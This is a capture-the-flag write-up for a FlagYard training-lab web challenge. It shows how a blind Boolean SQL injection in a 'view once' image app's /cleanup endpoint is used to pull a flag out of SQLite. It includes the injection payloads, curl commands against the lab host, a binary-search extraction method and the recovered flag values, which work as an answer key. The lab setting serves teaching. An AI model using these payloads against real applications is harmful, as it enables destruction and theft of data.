# ViewOnce

## Category
Web (FlagYard Training Labs, hard, 270 pts)

## Summary
A WhatsApp-style "view once" media app: upload an image, get a `/view/<token>` link,
the server claims to destroy it after a single view. The view-once row state is a
boolean side-channel, and `POST /cleanup` concatenates the `name` form field straight
into `DELETE FROM images WHERE name = '<name>'`. Chaining the two turns a data-*destroying*
feature into a data-*reading* one: a scoped `' OR (name='<sentinel>' AND (<cond>)) --`
payload deletes the sentinel row only when `<cond>` is true, and `GET /view/<sentinel>`
reports whether the row is gone. That gives a clean blind-Boolean oracle, used to
binary-search `unicode(substr((SELECT flag FROM flags LIMIT 1), pos, 1))` out of the
SQLite backend — one flag character at a time.

**Flag: `FlagY{4a943ee6342b125cfa6bdef0d99e72b2}`** (per-instance; the public writeup's
value `FlagY{f446fbf16fae4b2976e5d94d3425b942}` is from a different instance and does
**not** submit here).

## Steps

1. **Map the app.** `GET /` → upload UI (post `file` to `/upload`, ext-whitelist png/jpg/jpeg/gif).
   `POST /upload` → `{"message","success","view_link":"/view/<43-char base64url>"}` — no id/uuid/name echoed.
   `GET /view/<token>` → `<img src="/image/<uuid>_<original_name>">`, row marked consumed;
   a repeat GET answers "already been viewed"; `GET /image/<key>` serves raw bytes forever
   (the "once" is a lie, but the key's uuid+name are both random — that path alone leads nowhere).
   `POST /cleanup` → `{"message":"Image cleaned up successfully"}` for *any* `name`/`id` — the way in.

2. **Spot the three observable token states** (this is the oracle):
   - page contains `<img src="/image/...">` → row exists, unviewed
   - page contains `already been viewed` → row exists, consumed
   - neither marker → **row deleted**

3. **Kill the red herring.** `POST /cleanup` with `id`+`name` together deletes via a
   *parameterized* `id` branch, so injection looks harmless. Send **`name` alone**:
   `name=' OR 1=1 --` wipes the whole table → `name` is string-concatenated SQL. (SQLite.)

4. **Build the 1-bit oracle.** Upload a sentinel (`s_<hex>.png`), consume it once so the row
   persists in the "viewed" state, then:
   ```
   name=' OR (name='<sentinel_name>' AND (<CONDITION>)) --
   ```
   `CONDITION` TRUE → sentinel row deleted → plain page; FALSE → row survives → "already been viewed".

5. **Confirm schema, then exfiltrate.** Oracle checks:
   `EXISTS(SELECT 1 FROM sqlite_master WHERE type='table' AND name='flags')`,
   `EXISTS(SELECT 1 FROM pragma_table_info('flags') WHERE name='flag')`,
   `EXISTS(SELECT 1 FROM flags LIMIT 1)` — all TRUE, so the flag lives in `flags.flag`.
   Binary search per position: `unicode(substr((SELECT flag FROM flags LIMIT 1), pos, 1)) >= mid`
   over ASCII 32..126, stop at `}`.

6. **Independently re-verify** with a *different* predicate family (string equality + `length()`),
   not the binary search that produced the flag — see `Reproduce` step 3.

## Reproduce
```bash
cd FLAG_YARD/ViewOnce/extracted

# 1) extract (binary search over the /cleanup oracle; ~290 probes, prints [*] FLAG RECOVERED)
python3 solve_viewonce.py http://k9604aecf05c10236c77fa7a2ed5271ec.playat.flagyard.com

# 2) raw oracle in one shell line (sanity: name-only injection is fatal, id+name is not)
curl -s -X POST --data "name=' OR 1=1 --" http://<host>/cleanup
curl -s -X POST --data "id=1&name=' OR 1=1 --" http://<host>/cleanup   # parameterized path -> no-op

# 3) independent verification: per-character equality + length() + negative control
python3 verify_eq.py http://<host> \
  'FlagY{4a943ee6342b125cfa6bdef0d99e72b2}'
# -> length=39 MATCH, 39/39 char probes TRUE, negative control FALSE, "VERIFIED"
```

## Evidence
- `extracted/solve_viewonce.py` — extractor (binary search), prints the flag live.
- `extracted/verify_eq.py` — independent equality/length re-verification (all 39 chars TRUE, negative control FALSE).
- `extracted/run.log` — full extraction transcript from this instance.
- `extracted/flag_from_viewonce.txt` — recovered flag.
- `extracted/ViewOnce_Writeup.md`, `flag_public_ref.txt` — public writeup by Fares Badaj (@ptok3)
  (same bug, **different** flag — proof flags are per-instance).

## Root cause / lessons
- Unparameterized SQL on the `name` field of `/cleanup` (`WHERE name = '...'` concatenation).
- A dual-path handler (`id` parameterized, `name` concatenated) hides the bug from any test that
  sends both — always exercise each field in isolation.
- State that reflects row existence (deleted vs consumed vs present) is a boolean oracle even when
  no query output is ever returned.
- "Security" features can create the oracle: the view-once logic is exactly what makes the blind
  extraction possible.

## Flag
FlagY{4a943ee6342b125cfa6bdef0d99e72b2}
